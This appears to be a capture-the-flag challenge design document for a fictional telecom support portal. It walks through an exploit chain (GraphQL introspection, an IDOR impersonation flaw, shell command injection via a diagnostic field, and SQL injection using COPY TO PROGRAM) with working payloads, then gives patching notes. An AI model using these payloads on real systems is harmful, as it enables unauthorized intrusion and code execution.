# NovaLink Communications — Care Portal

## Challenge Description

> NovaLink Communications runs its residential and business subscriber
> operations through the Care Portal — a single GraphQL-backed platform
> used by customers and support agents alike. Registration is open to the
> public.
>
> Find a way into the platform's diagnostic tooling and retrieve the
> internal flag.
>
> `http://<host>:<port>/`

---

## Intended Exploit Path

### 1. Recon — GraphQL introspection

The portal serves everything through one endpoint, `/graphql`, with
standard introspection left enabled (the default for most GraphQL
libraries unless explicitly turned off — nobody did). A contestant fetches
the full schema:

```graphql
{ __type(name: "Mutation") { fields { name args { name type { name } } } } }
```

This reveals `register`, `login`, `submitTicket`, `updateProfile` — all
expected — and two that aren't linked anywhere in the UI:

```graphql
impersonateUser(ticketToken: String!): AuthPayload!
runDiagnostic(tool: String!, target: String!): DiagnosticResult!
```

### 2. Establish a foothold and learn the ticket format

Register a normal account and submit a ticket:

```graphql
mutation { register(username:"x", password:"xxxxxxxx", email:"x@x.com") { token } }
mutation { submitTicket(subject:"s", body:"b") { token } }
```

The returned token is `TCK-000004` — tickets are sequential integers
formatted `TCK-%06d`. Three lower IDs must already exist.

### 3. Broken authorization — `impersonateUser` (IDOR)

`impersonateUser` exists so a support agent, working an open ticket, can
preview the portal as that customer. It never checks that the caller
*is* an agent, and never checks that the ticket belongs to them — it just
mints a fresh JWT for whoever owns the ticket token supplied.

Walking the small, legitimate ID space (`TCK-000001` through
`TCK-000003`) finds `TCK-000001`, owned by `svc-noc-diag` — an internal
test account with the `agent` role, left over from validating this exact
preview feature after the CRM upgrade and never deprovisioned:

```graphql
mutation { impersonateUser(ticketToken:"TCK-000001") { token user { role } } }
```

Returns a valid JWT with `role: "agent"`.

### 4. OS command injection — `runDiagnostic`

With an agent-role token, `runDiagnostic` is now callable. It does check
the caller's role, and it does check that `tool` is one of `ping`,
`traceroute`, `nslookup` — but it builds the shell command by formatting
the **unsanitized** `target` argument straight into the string it hands
to `subprocess.run(..., shell=True)`. The tool-name allowlist creates the
illusion that input is validated; the field that's actually attacker
controlled isn't:

```graphql
mutation {
  runDiagnostic(tool:"ping", target:"127.0.0.1; id") { output }
}
```

The `output` field returns the raw stdout/stderr of the shell command
directly — this is a non-blind injection, which is also realistic: it's
exactly what a "run a diagnostic and show me the result" feature would
legitimately do.

### 5. Local recon — finding the internal service

From this shell (as `svc-diag`), enumerate local listening sockets the
same way a pentester would on a real box:

```graphql
mutation { runDiagnostic(tool:"ping", target:"127.0.0.1; ss -tln") { output } }
```

Output shows `127.0.0.1:5001 LISTEN` alongside Postgres on `5432` — a
service that isn't published by Docker and isn't referenced anywhere in
the portal's own code, discovered purely through recon.

### 6. SQL injection in the internal reporting service

A quick probe (`curl -s http://127.0.0.1:5001/internal/reports/reconciliation?report_date=2024-01-15`,
run the same way through the injection channel) returns a JSON invoice
list. The service was carried forward from the pre-CRM billing stack
specifically because it's "internal only" — and skipped parameterized
queries entirely for the same reason. `report_date` is concatenated
directly into the SQL string, and psycopg2's default `execute()` uses
PostgreSQL's simple query protocol, which allows stacked (semicolon
separated) statements:

```
report_date = 2024-01-15'; COPY (SELECT 1) TO PROGRAM
              'cat /flag/flag.txt > /tmp/flag_out.txt && chmod 644 /tmp/flag_out.txt'; --
```

`reporting_svc`'s membership in `pg_execute_server_program` means this
statement is legal, and `COPY ... TO PROGRAM` executes the shell command
**as the PostgreSQL server process's own OS user (`postgres`)** — a
distinct, higher-privileged identity than `svc-diag`, which is why the
command injection in step 4 alone was never enough to reach the flag.

The full injected value (percent-encoded so it survives both the shell
and the query string cleanly, single-quoted for `curl`) is delivered
through the *same* `runDiagnostic` channel as step 4/5 — this is a pivot
through an already-owned RCE primitive, not a second exploit:

```graphql
mutation {
  runDiagnostic(tool:"ping",
    target:"127.0.0.1; curl -s 'http://127.0.0.1:5001/internal/reports/reconciliation?report_date=<percent-encoded payload>'"
  ) { output }
}
```

### 7. Retrieve the flag

`postgres` created `/tmp/flag_out.txt` with the flag's contents and
world-readable permissions. One more call through the same channel:

```graphql
mutation { runDiagnostic(tool:"ping", target:"127.0.0.1; cat /tmp/flag_out.txt") { output } }
```

`output` contains the flag.

---

## Automation Details

No crons or scheduled jobs. All process startup is handled once, at
container boot, by `/entrypoint.sh`:

1. Starts the PostgreSQL 16 cluster (`pg_ctlcluster 16 main start`) and
   waits for `pg_isready`.
2. On first boot only (guarded by a marker file), renders
   `db/init.sql` with freshly generated, random role passwords and
   executes it — this is the only place the `novalink_app` /
   `reporting_svc` database credentials exist; nothing is hardcoded in
   the image.
3. Generates a random `JWT_SECRET` for this boot.
4. Launches `internal_reports.py` bound to `127.0.0.1:5001` as `svc-diag`.
5. Launches `main_app.py` under gunicorn (`0.0.0.0:5000`, 2 workers) as
   `svc-diag`.

---

## Patching Notes

- The exploit path does **not** depend on a specific PostgreSQL CVE — it
  relies on the `pg_execute_server_program` predefined role (available
  since PostgreSQL 11) being granted to an application role that also has
  an independent SQL injection. Patch by removing that grant (use a
  dedicated export worker instead) or by parameterizing the reporting
  query — either alone breaks the chain.
- `impersonateUser` needs an explicit check that
  `ticket.owner_id == caller.id OR caller.role in ('agent','admin')`.
- `runDiagnostic` needs `target` validated as a well-formed hostname/IP
  (or executed via `subprocess.run([...], shell=False)` with an argument
  list) rather than interpolated into a shell string.
- Dependency versions are pinned in `requirements.txt` to what was
  actually tested (Flask 3.1.3, ariadne 1.1.0, graphql-core 3.2.11,
  psycopg2-binary 2.9.12, PyJWT 2.13.0, gunicorn 26.0.0) — PyJWT in
  particular enforces `sub` as a string per RFC 7519, which the token
  issuer relies on.

---
